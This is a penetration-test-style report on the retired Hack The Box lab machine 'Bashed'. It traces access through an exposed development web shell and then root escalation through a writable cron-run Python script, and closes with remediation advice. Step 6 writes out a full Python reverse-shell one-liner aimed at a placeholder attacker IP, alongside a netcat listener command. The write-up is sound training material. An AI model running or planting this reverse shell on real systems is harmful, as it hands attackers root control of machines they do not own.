# Penetration Test Report: Hack The Box "Bashed"

| | |
| :--- | :--- |
| **Project Name** | Linux Server Penetration Test |
| **Target** | Hack The Box "Bashed" (IP: `10.10.10.68`) |
| **Test Date** | November 11, 2025 |
| **Report Date** | November 11, 2025 |
| **Classification** | Public |

---

## 1. Executive Summary

A penetration test was performed on the "Bashed" server. This assessment identified two critical vulnerabilities that, when chained together, resulted in a full compromise of the system, from an unauthenticated external attacker to complete `root` access.

The initial foothold was gained by discovering an exposed web shell left over from development. Subsequent on-host enumeration revealed a misconfigured cron job, which was exploited to escalate privileges from a low-privilege web user to the `root` user.

This report details the exploit path and provides clear recommendations to secure the system.

---

## 2. Scope & Methodology

### 2.1 Scope

The scope was a black-box test of the "Bashed" machine, identified by its IP address.

* **Target IP:** `10.10.10.68` (Standard IP for this retired HTB machine)

### 2.2 Methodology

The test simulated an external attacker attempting to gain unauthorized access. The methodology included:

1.  **Reconnaissance:** Nmap scanning for open ports.
2.  **Web Enumeration:** Using GoBuster to identify hidden directories on the web server (Port 80).
3.  **Initial Access:** Interacting with a discovered web shell.
4.  **Privilege Escalation:** Enumerating `sudo` privileges and system cron jobs to find an escalation path.

---

## 3. Summary of Findings

| Severity | Vulnerability Class | Finding |
| :--- | :--- | :--- |
| **Critical** | Security Misconfiguration | Privilege Escalation via Writable Cron Job |
| **High** | Security Misconfiguration | Exposed Development Web Shell |

---

## 4. Detailed Findings

This section provides a detailed description of each vulnerability in the attack chain.

### 4.1. Initial Access via Exposed Development Web Shell

* **Severity:** <font color="orange">**High**</font>
* **Vulnerability Class:** A05:2021-Security Misconfiguration
* **Location:** `/dev/phpbash.php`

**Description:**
The web server hosts a hidden directory named `/dev/`. This directory, likely used for development, was not removed before deployment and was discoverable using directory brute-forcing tools. Inside this directory is a file, `phpbash.php`, which is a fully functional web-based terminal. An attacker can use this to execute commands on the server as the `www-data` user.

**Steps to Reproduce:**
1.  An Nmap scan on `10.10.10.68` reveals Port 80 (HTTP) is open.
2.  A directory enumeration scan (e.g., `gobuster dir -u http://10.10.10.68 -w common.txt`) identifies the `/dev/` directory.
3.  Manually browsing to `http://10.10.10.68/dev/` reveals the `phpbash.php` file.
4.  Accessing `http://10.10.10.68/dev/phpbash.php` provides the attacker with a shell.
5.  **Result:** The attacker has a command shell as the low-privilege `www-data` user.

**Business Impact:**
* Provides an initial foothold for an attacker to conduct further enumeration of the internal system.
* Allows attackers to read sensitive configuration files, scripts, and potentially application source code.
* Serves as the staging ground for a privilege escalation attack (see Finding 4.2).

**Recommendation:**
* **Remove Unnecessary Files:** All development, testing, and debugging tools must be removed from production servers.
* **Directory Permissions:** If a directory is required, configure web server rules to deny access to it from the public internet.

---

### 4.2. Privilege Escalation via Writable Cron Job

* **Severity:** <font color="red">**Critical**</font>
* **Vulnerability Class:** A01:2021-Broken Access Control
* **Location:** `/scripts/test.py`

**Description:**
After gaining access as `www-data` (Finding 4.1), enumeration revealed that this user had `sudo` rights to run any command as the user `scriptmanager`. After switching to the `scriptmanager` user, further enumeration revealed a system-wide cron job, running as `root`, which executes the Python script `/scripts/test.py` every minute. The permissions on this `test.py` file were improperly configured, allowing the `scriptmanager` user to write to it.

An attacker can overwrite this script with a malicious payload (e.g., a reverse shell). When the cron job executes the script (within one minute), the payload is run as `root`, giving the attacker full control of the server.

**Steps to Reproduce:**
1.  From the `www-data` shell, run `sudo -l`.
2.  Observe `www-data` can run all commands as `scriptmanager` without a password.
3.  Gain a shell as `scriptmanager`: `sudo -u scriptmanager /bin/bash`.
4.  Enumerate cron jobs: `cat /etc/crontab`. Observe a job: `* * * * * root python /scripts/test.py`.
5.  Check permissions: `ls -l /scripts/test.py`. The file is writable by the `scriptmanager` user.
6.  Use `echo` to overwrite the file with a reverse shell payload:
    `echo 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("[Attacker_IP]",[Port]));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")' > /scripts/test.py`
7.  Start a Netcat listener on the attacker machine (`nc -lvnp [Port]`).
8.  **Result:** Within 60 seconds, the cron job runs the payload, and the attacker receives a shell as the `root` user.

**Business Impact:**
* A complete and total compromise of the server.
* An attacker gains `root` privileges, allowing them to install persistent malware (rootkits), steal all data, and pivot to attack other machines on the network.

**Recommendation:**
* **Enforce Principle of Least Privilege:** Files executed by `root` must *never* be writable by any other user. File permissions should be set to `root:root` and `chmod 755` (or stricter).
* **Limit Sudo Access:** The `www-data` user should not have `sudo` privileges. Sudo rules should be reviewed to ensure they are as specific and limited as possible.

---

## 5. Conclusion

The "Bashed" server was fully compromised due to two related misconfigurations. First, an exposed web shell provided an initial foothold. Second, improper file permissions on a `root`-owned cron job allowed for a trivial privilege escalation. This demonstrates the critical importance of secure configuration and a "defense in depth" approach.

---

This [walkthrough of the "Bashed" HTB box](https://www.youtube.com/watch?v=2DqdPcbYcy8) is a classic from IppSec and shows the exact process documented in this report.
http://googleusercontent.com/youtube_content/1
